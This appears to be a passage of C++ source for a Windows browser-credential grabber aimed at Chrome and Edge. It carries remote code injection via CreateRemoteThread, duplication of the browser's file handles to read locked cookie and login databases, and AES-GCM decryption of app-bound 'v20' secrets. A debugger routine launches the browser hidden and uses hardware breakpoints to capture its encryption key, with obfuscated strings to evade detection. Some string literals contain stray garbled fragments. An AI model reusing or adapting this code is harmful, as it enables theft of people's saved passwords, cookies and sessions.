    const BYTE xor_r82[] = {0x45, 0x33, 0xC0};
    emit(xor_r82, sizeof(xor_r82));
    const BYTE mov_rax2[] = {0x48, 0xB8};
    emit(mov_rax2, sizeof(mov_rax2));
    const uint64_t entry64 = entry;
    emit(&entry64, 8);
    const BYTE call_entry[] = {0xFF, 0xD0, 0x31, 0xC0, 0xC3};
    emit(call_entry, sizeof(call_entry));
    void* stub_remoto = VirtualAllocEx(proc, nullptr, sizeof(stub), MEM_COMMIT | MEM_RESERVE,
                                       PAGE_EXECUTE_READWRITE);
    if (!stub_remoto ||
        !WriteProcessMemory(proc, stub_remoto, stub, pos, nullptr)) {
        *erro = "stub entry";
        CloseHandle(proc);
        return false;
    }
    HANDLE th = CreateRemoteThread(
        proc, nullptr, 0,
        reinterpret_cast<LPTHREAD_START_ROUTINE>(stub_remoto), nullptr, 0, nullptr);
    if (!th) {
        *erro = "thread entry " + std::to_string(GetLastError());
        CloseHandle(proc);
        return false;
    }
    WaitForSingleObject(th, 10000);
    CloseHandle(th);
    CloseHandle(proc);
    return true;
}
// --------------------------------------------------------------- duplicacao

SnapshotHandles snapshot_handles(const Ntdll& api) {
    SnapshotHandles s{};
    s.buffer.resize(1 << 20);
    ULONG needed = 0;
    NTSTATUS status = kInfoLengthMismatch;
    for (int t = 0; t < 10; ++t) {
        status = api.query(kSystemExtendedHandleInformation, s.buffer.data(),
                           static_cast<ULONG>(s.buffer.size()), &needed);
        if (status != kInfoLengthMismatch) break;
        s.buffer.resize(s.buffer.size() * 2 + 4096);
    }
    if (status < 0) return s;
    s.info = reinterpret_cast<const HandleInfoEx*>(s.buffer.data());
    s.ok = true;
    return s;
}

std::vector<DWORD> pids_do_processo(const wchar_t* nome) {
    std::vector<DWORD> pids;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return pids;
    PROCESSENTRY32W entry{};
    entry.dwSize = sizeof(entry);
    if (Process32FirstW(snap, &entry)) {
        do {
            if (_wcsicmp(entry.szExeFile, nome) == 0) pids.push_back(entry.th32ProcessID);
        } while (Process32NextW(snap, &entry));
    }
    CloseHandle(snap);
    return pids;
}

std::wstring process_command_line(const Ntdll& api, DWORD pid) {
    if (!api.query_process) return {};
    HANDLE proc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!proc) return {};
    std::vector<unsigned char> buffer(4096);
    ULONG needed = 0;
    NTSTATUS status = api.query_process(proc, kProcessCommandLineInformation,
                                        buffer.data(),
                                        static_cast<ULONG>(buffer.size()), &needed);
    if (status == kInfoLengthMismatch && needed > 0) {
        buffer.resize(needed + 64);
        status = api.query_process(proc, kProcessCommandLineInformation, buffer.data(),
                                   static_cast<ULONG>(buffer.size()), &needed);
    }
    CloseHandle(proc);
    if (status < 0) return {};
    const auto* text = reinterpret_cast<const UNICODE_STRING*>(buffer.data());
    if (!text->Buffer || text->Length == 0) return {};
    return std::wstring(text->Buffer, text->Length / sizeof(wchar_t));
}

DWORD achar_browser_aberto(const Ntdll& api, const wchar_t* exe_nome) {
    for (DWORD pid : pids_do_processo(exe_nome)) {
        const std::wstring cmd = process_command_line(api, pid);
        if (cmd.empty()) continue;
        if (cmd.find(L"--type=") != std::wstring::npos) continue;
        return pid;  // processo browser (sem --type)
    }
    return 0;
}
std::vector<unsigned char> read_via_handle(HANDLE handle, size_t cap) {
    std::vector<unsigned char> data;
    LARGE_INTEGER zero{};
    if (!SetFilePointerEx(handle, zero, nullptr, FILE_BEGIN)) return data;
    LARGE_INTEGER size{};
    if (!GetFileSizeEx(handle, &size) || size.QuadPart <= 0) return data;
    const size_t take = size.QuadPart > static_cast<LONGLONG>(cap)
                            ? cap
                            : static_cast<size_t>(size.QuadPart);
    data.resize(take);
    size_t done = 0;
    while (done < take) {
        DWORD chunk = static_cast<DWORD>(std::min<size_t>(take - done, 1u << 20));
        DWORD read = 0;
        if (!ReadFile(handle, data.data() + done, chunk, &read, nullptr) || read == 0) break;
        done += read;
    }
    data.resize(done);
    return data;
}

bool ends_with_ci(const std::wstring& text, const std::wstring& suffix) {
    if (text.size() < suffix.size()) return false;
    return _wcsicmp(text.c_str() + (text.size() - suffix.size()), suffix.c_str()) == 0;
}

std::vector<unsigned char> read_locked(const Ntdll& api, const std::wstring& path,
                                       std::wstring* origem,
                                       const wchar_t* exe_nome) {
    HANDLE direct = CreateFileW(path.c_str(), GENERIC_READ,
                                FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                nullptr, OPEN_EXISTING, 0, nullptr);
    if (direct != INVALID_HANDLE_VALUE) {
        if (origem) *origem = L"open-direto";
        auto data = read_via_handle(direct, 64u * 1024u * 1024u);
        CloseHandle(direct);
        return data;
    }
    SnapshotHandles snap = snapshot_handles(api);
    if (!snap.ok) return {};
    wchar_t temp_file[MAX_PATH] = {};
    GetTempPathW(MAX_PATH, temp_file);
    wcscat_s(temp_file, MAX_PATH, L"2p_type_probe.bin");
    HANDLE own = CreateFileW(temp_file, GENERIC_READ | GENERIC_WRITE, 0, nullptr,
                             CREATE_ALWAYS, FILE_ATTRIBUTE_TEMPORARY, nullptr);
    USHORT file_type_index = 0;
    if (own != INVALID_HANDLE_VALUE) {
        for (ULONG_PTR i = 0; i < snap.info->NumberOfHandles; ++i) {
            if (snap.info->Handles[i].UniqueProcessId == GetCurrentProcessId() &&
                snap.info->Handles[i].HandleValue == own) {
                file_type_index = snap.info->Handles[i].ObjectTypeIndex;
                break;
            }
        }
        CloseHandle(own);
        DeleteFileW(temp_file);
    }
    for (DWORD pid : pids_do_processo(exe_nome)) {
        const std::wstring cmd = process_command_line(api, pid);
        if (cmd.find(XOBFW(L"network.mojom.NetworkService")) == std::wstring::npos &&
            cmd.find(XOBFW(L"--utility-sub-type=network")) == std::wstring::npos) {
            continue;
        }
        HANDLE proc = OpenProcess(PROCESS_DUP_HANDLE | PROCESS_QUERY_LIMITED_INFORMATION,
                                  FALSE, pid);
        if (!proc) continue;
        for (ULONG_PTR i = 0; i < snap.info->NumberOfHandles; ++i) {
            const HandleEntryEx& entry = snap.info->Handles[i];
            if (entry.UniqueProcessId != pid) continue;
            if (file_type_index && entry.ObjectTypeIndex != file_type_index) continue;
            HANDLE dup = nullptr;
            if (api.duplicate(proc, entry.HandleValue, GetCurrentProcess(), &dup, 0, 0,
                              DUPLICATE_SAME_ACCESS) < 0 ||
                !dup)
                continue;
            if (GetFileType(dup) != FILE_TYPE_DISK) {
                CloseHandle(dup);
                continue;
            }
            wchar_t final_path[32768] = {};
            DWORD n = GetFinalPathNameByHandleW(dup, final_path,
                                                static_cast<DWORD>(std::size(final_path)),
                                                FILE_NAME_NORMALIZED);
            if (n > 0 && n < std::size(final_path)) {
                std::wstring nome(final_path, n);
                if (ends_with_ci(nome, path)) {
                    if (origem) *origem = L"handle-duplicado pid=" + std::to_wstring(pid);
                    auto data = read_via_handle(dup, 64u * 1024u * 1024u);
                    CloseHandle(dup);
                    CloseHandle(proc);
                    return data;
                }
            }
            CloseHandle(dup);
        }
        CloseHandle(proc);
    }
    return {};
}

// ------------------------------------------------------------------ sqlite

struct Sqlite {
    HMODULE lib = nullptr;
    void* (*open_v2)(const char*, void**, int, const char*) = nullptr;
    int (*close)(void*) = nullptr;
    int (*prepare)(void*, const char*, int, void**, const char**) = nullptr;
    int (*step)(void*) = nullptr;
    int (*finalize)(void*) = nullptr;
    const unsigned char* (*col_text)(void*, int) = nullptr;
    const void* (*col_blob)(void*, int) = nullptr;
    int (*col_bytes)(void*, int) = nullptr;
    long long (*col_int64)(void*, int) = nullptr;
};

Sqlite load_sqlite() {
    Sqlite s{};
    s.lib = LoadLibraryW(L"winsqlite3.dll");
    if (!s.lib) return s;
    s.open_v2 = reinterpret_cast<decltype(s.open_v2)>(GetProcAddress(s.lib, "sqlite3_open_v2"));
    s.close = reinterpret_cast<decltype(s.close)>(GetProcAddress(s.lib, "sqlite3_close"));
    s.prepare = reinterpret_cast<decltype(s.prepare)>(GetProcAddress(s.lib, "sqlite3_prepare_v2"));
    s.step = reinterpret_cast<decltype(s.step)>(GetProcAddress(s.lib, "sqlite3_step"));
    s.finalize = reinterpret_cast<decltype(s.finalize)>(GetProcAddress(s.lib, "sqlite3_finalize"));
    s.col_text = reinterpret_cast<decltype(s.col_text)>(GetProcAddress(s.lib, "sqlite3_column_text"));
    s.col_blob = reinterpret_cast<decltype(s.col_blob)>(GetProcAddress(s.lib, "sqlite3_column_blob"));
    s.col_bytes = reinterpret_cast<decltype(s.col_bytes)>(GetProcAddress(s.lib, "sqlite3_column_bytes"));
    s.col_int64 = reinterpret_cast<decltype(s.col_int64)>(GetProcAddress(s.lib, "sqlite3_column_int64"));
    return s;
}

// ------------------------------------------------------------------ crypto

std::vector<unsigned char> sha256(const std::string& text) {
    BCRYPT_ALG_HANDLE alg = nullptr;
    BCRYPT_HASH_HANDLE hash = nullptr;
    std::vector<unsigned char> digest;
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_SHA256_ALGORITHM, nullptr, 0) != 0)
        return digest;
    if (BCryptCreateHash(alg, &hash, nullptr, 0, nullptr, 0, 0) != 0) {
        BCryptCloseAlgorithmProvider(alg, 0);
        return digest;
    }
    digest.resize(32);
    if (BCryptHashData(hash, reinterpret_cast<PUCHAR>(const_cast<char*>(text.data())),
                       static_cast<ULONG>(text.size()), 0) == 0 &&
        BCryptFinishHash(hash, digest.data(), 32, 0) == 0) {
        BCryptDestroyHash(hash);
        BCryptCloseAlgorithmProvider(alg, 0);
        return digest;
    }
    BCryptDestroyHash(hash);
    BCryptCloseAlgorithmProvider(alg, 0);
    digest.clear();
    return digest;
}

bool aes_gcm_decrypt(const std::vector<unsigned char>& key,
                     const unsigned char* blob, size_t blob_n,
                     std::vector<unsigned char>& plain) {
    if (blob_n < 3 + 12 + 16 + 1) return false;
    if (memcmp(blob, "v20", 3) != 0) return false;
    BCRYPT_ALG_HANDLE alg = nullptr;
    BCRYPT_KEY_HANDLE hkey = nullptr;
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, nullptr, 0) != 0)
        return false;
    if (BCryptSetProperty(alg, BCRYPT_CHAINING_MODE,
                          reinterpret_cast<PUCHAR>(const_cast<wchar_t*>(BCRYPT_CHAIN_MODE_GCM)),
                          sizeof(BCRYPT_CHAIN_MODE_GCM), 0) != 0) {
        BCryptCloseAlgorithmProvider(alg, 0);
        return false;
    }
    if (BCryptGenerateSymmetricKey(alg, &hkey, nullptr, 0,
                                   const_cast<PUCHAR>(key.data()),
                                   static_cast<ULONG>(key.size()), 0) != 0) {
        BCryptCloseAlgorithmProvider(alg, 0);
        return false;
    }
    const unsigned char* iv = blob + 3;
    const unsigned char* tag = blob + blob_n - 16;
    const size_t ct_len = blob_n - 3 - 12 - 16;
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
    BCRYPT_INIT_AUTH_MODE_INFO(info);
    info.pbNonce = const_cast<PUCHAR>(iv);
    info.cbNonce = 12;
    info.pbTag = const_cast<PUCHAR>(tag);
    info.cbTag = 16;
    plain.assign(ct_len, 0);
    ULONG written = 0;
    const NTSTATUS st = BCryptDecrypt(hkey, const_cast<PUCHAR>(blob + 15),
                                      static_cast<ULONG>(ct_len), &info, nullptr, 0,
                                      plain.data(), static_cast<ULONG>(plain.size()),
                                      &written, 0);
    BCryptDestroyKey(hkey);
    BCryptCloseAlgorithmProvider(alg, 0);
    if (st != 0) {
        plain.clear();
        return false;
    }
    plain.resize(written);
    return true;
}

// ---------------------------------------------------------------- resultado

std::string chave_de_arquivo(const std::wstring& path) {
    const std::string json = read_file_text(path);
    const size_t p = json.find("\"key\":\"");
    if (p == std::string::npos) return {};
    const size_t ini = p + 7;
    const size_t fim = json.find('"', ini);
    if (fim == std::string::npos) return {};
    return json.substr(ini, fim - ini);
}

// ---------------------------------------------------------------- ABE por debugger
// Segunda via: sobe o navegador suspenso, anexa como debugger, acha o xref do
// ancora "OSCrypt.AppBoundProvider.Decrypt.ResultCode" e le a chave v20 de um
// hardware breakpoint. Base: ElevationKatz/ChromeKatz. Sem COM, sem injecao e
// sem privilegio elevado (roda como usuario comum).

struct debug_capture {
    bool ok = false;
    std::string error;
    DWORD pid = 0;
    std::vector<std::vector<unsigned char>> candidates;
};

void abe_trace(const std::string& texto) {
    wchar_t pref[4] = {};
    if (GetEnvironmentVariableW(L"GRABBER_ABE_TRACE", pref, 4) == 0) return;
    wchar_t temp[MAX_PATH] = {};
    if (GetTempPathW(MAX_PATH, temp) == 0) return;
    const std::wstring path = std::wstring(temp) + L"2p_abe_trace.log";
    HANDLE f = CreateFileW(path.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ, nullptr,
                           OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return;
    DWORD escrito = 0;
    WriteFile(f, texto.data(), static_cast<DWORD>(texto.size()), &escrito, nullptr);
    WriteFile(f, "\r\nOBF(XOBF(", 2, &escrito, nullptr);
    CloseHandle(f);
}

bool mesmo_usuario(HANDLE processo) {
    HANDLE atual = nullptr;
    HANDLE alvo = nullptr;
    BYTE buf_a[512] = {};
    BYTE buf_b[512] = {};
    DWORD tam_a = 0;
    DWORD tam_b = 0;
    bool igual = false;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &atual)) {
        if (OpenProcessToken(processo, TOKEN_QUERY, &alvo)) {
            if (GetTokenInformation(atual, TokenUser, buf_a, sizeof(buf_a), &tam_a) &&
                GetTokenInformation(alvo, TokenUser, buf_b, sizeof(buf_b), &tam_b)) {
                auto* ua = reinterpret_cast<TOKEN_USER*>(buf_a);
                auto* ub = reinterpret_cast<TOKEN_USER*>(buf_b);
                igual = EqualSid(ua->User.Sid, ub->User.Sid) != FALSE;
            }
            CloseHandle(alvo);
        }
        CloseHandle(atual);
    }
    return igual;
}

void matar_processos_do_usuario(const wchar_t* exe_nome, DWORD excluir_pid) {
    for (DWORD id : pids_do_processo(exe_nome)) {
        if (id == excluir_pid || id == GetCurrentProcessId()) continue;
        HANDLE p = OpenProcess(PROCESS_TERMINATE | PROCESS_QUERY_LIMITED_INFORMATION,
                               FALSE, id);
        if (!p) continue;
        if (mesmo_usuario(p)) TerminateProcess(p, 0);
        CloseHandle(p);
    }
}

bool sem_browser_do_usuario(const wchar_t* exe_nome) {
    for (DWORD id : pids_do_processo(exe_nome)) {
        if (id == GetCurrentProcessId()) continue;
        HANDLE p = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, id);
        if (!p) continue;
        const bool igual = mesmo_usuario(p);
        CloseHandle(p);
        if (igual) return false;
    }
    return true;
}

BOOL CALLBACK esconder_janela_cb(HWND hwnd, LPARAM lp) {
    DWORD pid = 0;
    GetWindowThreadProcessId(hwnd, &pid);
    if (pid == static_cast<DWORD>(lp)) ShowWindow(hwnd, SW_HIDE);
    return TRUE;
}

void esconder_janelas_do_processo(DWORD pid) {
    EnumWindows(esconder_janela_cb, static_cast<LPARAM>(pid));
}

using NtGetNextThreadFn = NTSTATUS(NTAPI*)(HANDLE, HANDLE, ACCESS_MASK, ULONG, ULONG,
                                          PHANDLE);

NtGetNextThreadFn obter_nt_get_next_thread() {
    static NtGetNextThreadFn fn = nullptr;
    static bool carregado = false;
    if (!carregado) {
        carregado = true;
        HMODULE ntdll = GetModuleHandleW(L"))ntdll.dll");
        if (ntdll) {
            fn = reinterpret_cast<NtGetNextThreadFn>(
                GetProcAddress(ntdll, "NtGetNextThread"));
        }
    }
    return fn;
}

constexpr ACCESS_MASK kThreadAcesso =
    THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME |
    THREAD_QUERY_INFORMATION;

bool escrever_debug_regs(HANDLE thread, const std::vector<uint64_t>& slots) {
    CONTEXT ctx{};
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (!GetThreadContext(thread, &ctx)) return false;
    ctx.Dr0 = ctx.Dr1 = ctx.Dr2 = ctx.Dr3 = 0;
    ctx.Dr6 = 0;
    ctx.Dr7 = 0;
    for (size_t i = 0; i < slots.size() && i < 4; ++i) {
        if (i == 0) ctx.Dr0 = slots[i];
        else if (i == 1) ctx.Dr1 = slots[i];
        else if (i == 2) ctx.Dr2 = slots[i];
        else ctx.Dr3 = slots[i];
        ctx.Dr7 |= (1ULL << i);
    }
    return SetThreadContext(thread, &ctx) != FALSE;
}

bool armar_todos_os_threads(HANDLE processo, const std::vector<uint64_t>& slots) {
    NtGetNextThreadFn next = obter_nt_get_next_thread();
    if (!next) return false;
    HANDLE anterior = nullptr;
    bool algum = false;
    for (;;) {
        HANDLE atual = nullptr;
        const NTSTATUS st = next(processo, anterior, kThreadAcesso, 0, 0, &atual);
        if (anterior) CloseHandle(anterior);
        if (st < 0) break;
        if (SuspendThread(atual) != static_cast<DWORD>(-1)) {
            if (escrever_debug_regs(atual, slots)) algum = true;
            ResumeThread(atual);
        }
        anterior = atual;
    }
    if (anterior) CloseHandle(anterior);
    return algum;
}

struct secao_remota {
    uint32_t va = 0;
    uint32_t tamanho = 0;
};

bool achar_secao(HANDLE processo, uint64_t base, const char* nome, secao_remota* out) {
    IMAGE_DOS_HEADER dos{};
    if (!ReadProcessMemory(processo, reinterpret_cast<LPCVOID>(base), &dos,
                           sizeof(dos), nullptr) ||
        dos.e_magic != IMAGE_DOS_SIGNATURE) {
        return false;
    }
    IMAGE_NT_HEADERS64 nt{};
    if (!ReadProcessMemory(processo, reinterpret_cast<LPCVOID>(base + dos.e_lfanew),
                           &nt, sizeof(nt), nullptr) ||
        nt.Signature != IMAGE_NT_SIGNATURE) {
        return false;
    }
    const uint64_t tabela = base + dos.e_lfanew + sizeof(DWORD) +
                            sizeof(IMAGE_FILE_HEADER) + nt.FileHeader.SizeOfOptionalHeader;
    for (WORD i = 0; i < nt.FileHeader.NumberOfSections; ++i) {
        IMAGE_SECTION_HEADER sh{};
        if (!ReadProcessMemory(processo,
                               reinterpret_cast<LPCVOID>(tabela +
                                                         i * sizeof(IMAGE_SECTION_HEADER)),
                               &sh, sizeof(sh), nullptr)) {
            continue;
        }
        char nome_sec[9] = {};
        memcpy(nome_sec, sh.Name, 8);
        if (_stricmp(nome_sec, nome) != 0) continue;
        out->va = sh.VirtualAddress;
        out->tamanho = sh.Misc.VirtualSize ? sh.Misc.VirtualSize : sh.SizeOfRawData;
        return out->tamanho > 0;
    }
    return false;
}

bool ler_remoto(HANDLE processo, uint64_t va, size_t n,
                std::vector<unsigned char>& out) {
    out.assign(n, 0);
    SIZE_T lidos = 0;
    return ReadProcessMemory(processo, reinterpret_cast<LPCVOID>(va), out.data(), n,
                             &lidos) != FALSE && lidos == n;
}

uint64_t achar_ancora_abe(HANDLE processo, uint64_t base) {
    // "OSCrypt.AppBoundProvider.Decrypt.ResultCode\0" XOR 0x37 (sem plaintext)
    static const unsigned char kAnchorEnc[44] = {
        0x78, 0x64, 0x74, 0x45, 0x4e, 0x47, 0x43, 0x19, 0x76, 0x47, 0x47,
        0x75, 0x58, 0x42, 0x59, 0x53, 0x67, 0x45, 0x58, 0x41, 0x5e, 0x53,
        0x52, 0x45, 0x19, 0x73, 0x52, 0x54, 0x45, 0x4e, 0x47, 0x43, 0x19,
        0x65, 0x52, 0x44, 0x42, 0x5b, 0x43, 0x74, 0x58, 0x53, 0x52, 0x37,
    };
    unsigned char anchor[44] = {};
    for (size_t i = 0; i < sizeof(anchor); ++i) anchor[i] = kAnchorEnc[i] ^ 0x37;
    secao_remota sec{};
    if (!achar_secao(processo, base, ".rdata", &sec)) return 0;
    const size_t kChunk = 4u * 1024u * 1024u;
    const size_t kOverlap = 64;
    for (uint64_t offset = 0; offset < sec.tamanho; offset += kChunk) {
        const size_t take = static_cast<size_t>(
            std::min<uint64_t>(kChunk + kOverlap, sec.tamanho - offset));
        std::vector<unsigned char> buf;
        if (!ler_remoto(processo, base + sec.va + offset, take, buf)) break;
        const size_t limite = std::min<size_t>(take, kChunk);
        for (size_t i = 0; i + sizeof(anchor) <= take && i < limite; ++i) {
            if (memcmp(&buf[i], anchor, sizeof(anchor)) == 0) {
                return base + sec.va + offset + i;
            }
        }
    }
    return 0;
}

std::vector<uint64_t> achar_xrefs_lea_rcx(HANDLE processo, uint64_t base,
                                          uint64_t alvo) {
    std::vector<uint64_t> hits;
    secao_remota sec{};
    if (!achar_secao(processo, base, ".text", &sec)) return hits;
    const size_t kChunk = 4u * 1024u * 1024u;
    const size_t kOverlap = 16;
    for (uint64_t offset = 0; offset < sec.tamanho && hits.size() < 4;
         offset += kChunk) {
        const size_t take = static_cast<size_t>(
            std::min<uint64_t>(kChunk + kOverlap, sec.tamanho - offset));
        std::vector<unsigned char> buf;
        if (!ler_remoto(processo, base + sec.va + offset, take, buf)) break;
        const size_t limite = std::min<size_t>(take, kChunk);
        for (size_t i = 0; i + 7 <= take && i < limite; ++i) {
            if (buf[i] != 0x48 || buf[i + 1] != 0x8D || buf[i + 2] != 0x0D) continue;
            int32_t disp = 0;
            memcpy(&disp, &buf[i + 3], sizeof(disp));
            const uint64_t instr = base + sec.va + offset + i;
            const uint64_t efetivo = instr + 7 + static_cast<int64_t>(disp);
            if (efetivo != alvo) continue;
            hits.push_back(instr);
            if (hits.size() >= 4) break;
        }
    }
    return hits;
}

std::wstring nome_da_dll(HANDLE processo, const LOAD_DLL_DEBUG_INFO& info) {
    if (!info.lpImageName) return {};
    uint64_t pointer = 0;
    if (!ReadProcessMemory(processo, info.lpImageName, &pointer, sizeof(pointer),
                           nullptr) ||
        !pointer) {
        return {};
    }
    std::vector<unsigned char> buf(2048, 0);
    SIZE_T lidos = 0;
    if (!ReadProcessMemory(processo, reinterpret_cast<LPCVOID>(pointer), buf.data(),
                           buf.size(), &lidos) ||
        lidos < 2) {
        return {};
    }
    std::wstring nome;
    if (info.fUnicode) {
        const size_t total = lidos / sizeof(wchar_t);
        const auto* texto = reinterpret_cast<const wchar_t*>(buf.data());
        size_t n = 0;
        while (n < total && texto[n]) ++n;
        nome.assign(texto, n);
    } else {
        const char* texto = reinterpret_cast<const char*>(buf.data());
        size_t n = 0;
        while (n < lidos && texto[n]) ++n;
        const int precisao = MultiByteToWideChar(CP_ACP, 0, texto, static_cast<int>(n),
                                                nullptr, 0);
        if (precisao > 0) {
            nome.resize(static_cast<size_t>(precisao));
            MultiByteToWideChar(CP_ACP, 0, texto, static_cast<int>(n), nome.data(),
                                precisao);
        }
    }
    const size_t barra = nome.find_last_of(L"\\/");
    if (barra != std::wstring::npos) nome = nome.substr(barra + 1);
    return nome;
}

void adicionar_candidato(std::vector<std::vector<unsigned char>>& candidatos,
                         const unsigned char* dados) {
    std::vector<unsigned char> chave(dados, dados + 32);
    for (const auto& existente : candidatos) {
        if (existente == chave) return;
    }
    candidatos.push_back(std::move(chave));
}

void coletar_candidatos(HANDLE processo, const CONTEXT& ctx,
                        std::vector<std::vector<unsigned char>>& candidatos) {
    const uint64_t regs[15] = {
        ctx.R15, ctx.R14, ctx.Rax, ctx.Rbx, ctx.Rcx, ctx.Rdx, ctx.Rsi, ctx.Rdi,
        ctx.Rbp, ctx.R8,  ctx.R9,  ctx.R10, ctx.R11, ctx.R12, ctx.R13,
    };
    for (uint64_t valor : regs) {
        if (!valor) continue;
        unsigned char direto[32] = {};
        SIZE_T lidos = 0;
        if (ReadProcessMemory(processo, reinterpret_cast<LPCVOID>(valor), direto,
                              sizeof(direto), &lidos) &&
            lidos == sizeof(direto)) {
            adicionar_candidato(candidatos, direto);
        }
        uint64_t ponteiro = 0;
        if (ReadProcessMemory(processo, reinterpret_cast<LPCVOID>(valor), &ponteiro,
                              sizeof(ponteiro), &lidos) &&
            lidos == sizeof(ponteiro) && ponteiro && ponteiro != valor) {
            unsigned char via_ptr[32] = {};
            if (ReadProcessMemory(processo, reinterpret_cast<LPCVOID>(ponteiro),
                                  via_ptr, sizeof(via_ptr), &lidos) &&
                lidos == sizeof(via_ptr)) {
                adicionar_candidato(candidatos, via_ptr);
            }
        }
    }
}

bool capturar_candidatos(HANDLE processo, DWORD pid, const wchar_t* modulo_alvo,
                         std::vector<std::vector<unsigned char>>& candidatos,
                         std::string& erro) {
    std::vector<uint64_t> slots;
    bool modulo_visto = false;
    bool parar = false;
    const ULONGLONG inicio = GetTickCount64();
    const ULONGLONG limite = 30000;
    DEBUG_EVENT evento{};
    while (!parar && GetTickCount64() - inicio < limite) {
        // Nao esconder a janela aqui: ShowWindow sincrono num processo parado
        // no evento de debug pode travar o laco (deadlock). A janela ja nasce
        // oculta via STARTF_USESHOWWINDOW.
        if (!WaitForDebugEvent(&evento, 100)) continue;
        DWORD continuar = DBG_CONTINUE;
        switch (evento.dwDebugEventCode) {
        case EXCEPTION_DEBUG_EVENT: {
            const EXCEPTION_RECORD& rec = evento.u.Exception.ExceptionRecord;
            if (rec.ExceptionCode != EXCEPTION_BREAKPOINT) {
                char buf[128] = {};
                std::snprintf(buf, sizeof(buf), "exc pid=%lu code=0x%08lx first=%lu",
                              static_cast<unsigned long>(evento.dwProcessId),
                              static_cast<unsigned long>(rec.ExceptionCode),
                              static_cast<unsigned long>(evento.u.Exception.dwFirstChance));
                abe_trace(buf);
            }
            if (evento.dwProcessId == pid &&
                rec.ExceptionCode == EXCEPTION_SINGLE_STEP && !slots.empty()) {
                HANDLE thread = OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT |
                                               THREAD_QUERY_INFORMATION,
                                           FALSE, evento.dwThreadId);
                if (thread) {
                    CONTEXT ctx{};
                    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS | CONTEXT_INTEGER |
                                       CONTEXT_CONTROL;
                    if (GetThreadContext(thread, &ctx)) {
                        coletar_candidatos(processo, ctx, candidatos);
                        std::vector<uint64_t> nenhum;
                        escrever_debug_regs(thread, nenhum);
                    }
                    CloseHandle(thread);
                }
                if (!candidatos.empty()) {
                    std::vector<uint64_t> nenhum;
                    armar_todos_os_threads(processo, nenhum);
                    parar = true;
                }
                continuar = DBG_CONTINUE;
            } else if (rec.ExceptionCode == EXCEPTION_BREAKPOINT &&
                       evento.u.Exception.dwFirstChance) {
                continuar = DBG_CONTINUE;
            } else {
                continuar = DBG_EXCEPTION_NOT_HANDLED;
            }
            break;
        }
        case CREATE_THREAD_DEBUG_EVENT:
            if (evento.dwProcessId == pid && !slots.empty()) {
                HANDLE thread = OpenThread(
                    THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME |
                        THREAD_QUERY_INFORMATION,
                    FALSE, evento.dwThreadId);
                if (thread) {
                    if (SuspendThread(thread) != static_cast<DWORD>(-1)) {
                        escrever_debug_regs(thread, slots);
                        ResumeThread(thread);
                    }
                    CloseHandle(thread);
                }
            }
            break;
        case LOAD_DLL_DEBUG_EVENT:
            if (evento.dwProcessId == pid && slots.empty() && !modulo_visto) {
                const std::wstring nome = nome_da_dll(processo, evento.u.LoadDll);
                if (_wcsicmp(nome.c_str(), modulo_alvo) == 0) {
                    modulo_visto = true;
                    const uint64_t base = reinterpret_cast<uint64_t>(
                        evento.u.LoadDll.lpBaseOfDll);
                    char tracel[128] = {};
                    std::snprintf(tracel, sizeof(tracel), "modulo=%ls base=0x%llx",
                                  modulo_alvo,
                                  static_cast<unsigned long long>(base));
                    abe_trace(tracel);
                    const uint64_t ancora = achar_ancora_abe(processo, base);
                    if (!ancora) {
                        erro = "ancora AppBound nao encontrada";
                        abe_trace("ancora nao encontrada");
                        break;
                    }
                    slots = achar_xrefs_lea_rcx(processo, base, ancora);
                    if (slots.empty()) {
                        erro = "xref LEA RCX nao encontrado";
                        abe_trace("xref nao encontrado");
                        break;
                    }
                    char trace2[128] = {};
                    std::snprintf(trace2, sizeof(trace2), "ancora=0x%llx slots=%zu",
                                  static_cast<unsigned long long>(ancora),
                                  slots.size());
                    abe_trace(trace2);
                    if (!armar_todos_os_threads(processo, slots)) {
                        erro = "falha ao armar hardware breakpoints";
                        abe_trace("falha ao armar");
                        slots.clear();
                    } else {
                        abe_trace("breakpoints armados");
                    }
                }
            }
            break;
        case EXIT_PROCESS_DEBUG_EVENT:
            if (evento.dwProcessId == pid) {
                parar = true;
                abe_trace("processo principal saiu");
            }
            break;
        default:
            break;
        }
        ContinueDebugEvent(evento.dwProcessId, evento.dwThreadId, continuar);
    }
    abe_trace("loop_saiu");
    if (!slots.empty()) {
        std::vector<uint64_t> nenhum;
        abe_trace("limpando_bp");
        armar_todos_os_threads(processo, nenhum);
        abe_trace("bp_limpos");
    }
    if (candidatos.empty() && erro.empty()) {
        erro = modulo_visto ? "sem hit de hardware breakpoint" : "modulo nao carregou";
    }
    return !candidatos.empty();
}

debug_capture capturar_chave_por_debugger(const Navegador& nav) {
    debug_capture resultado;
    const std::wstring exe_nome = nav.edge ? L"msedge.exe" : L"chrome.exe";
    const wchar_t* modulo = nav.edge ? L"msedge.dll" : L"chrome.dll";
    // A via debugger precisa do perfil default para o navegador derivar a
    // chave app-bound no boot. Ela NAO mata mais o navegador do usuario: se
    // houver instancia aberta, devolve erro e a via COM (que le o SQLite
    // travado por handle duplicado, sem fechar nada) segue como caminho normal.
    if (!sem_browser_do_usuario(exe_nome.c_str())) {
        resultado.error =
            "navegador aberto: debugger nao fecha instancias; use a via COM";
        abe_trace("dbg_recusado_browser_aberto");
        return resultado;
    }
    abe_trace("dbg_modo=defaultOBF(XOBF(");
    for (int tentativa = 0; tentativa < 2; ++tentativa) {
        STARTUPINFOW si{};
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
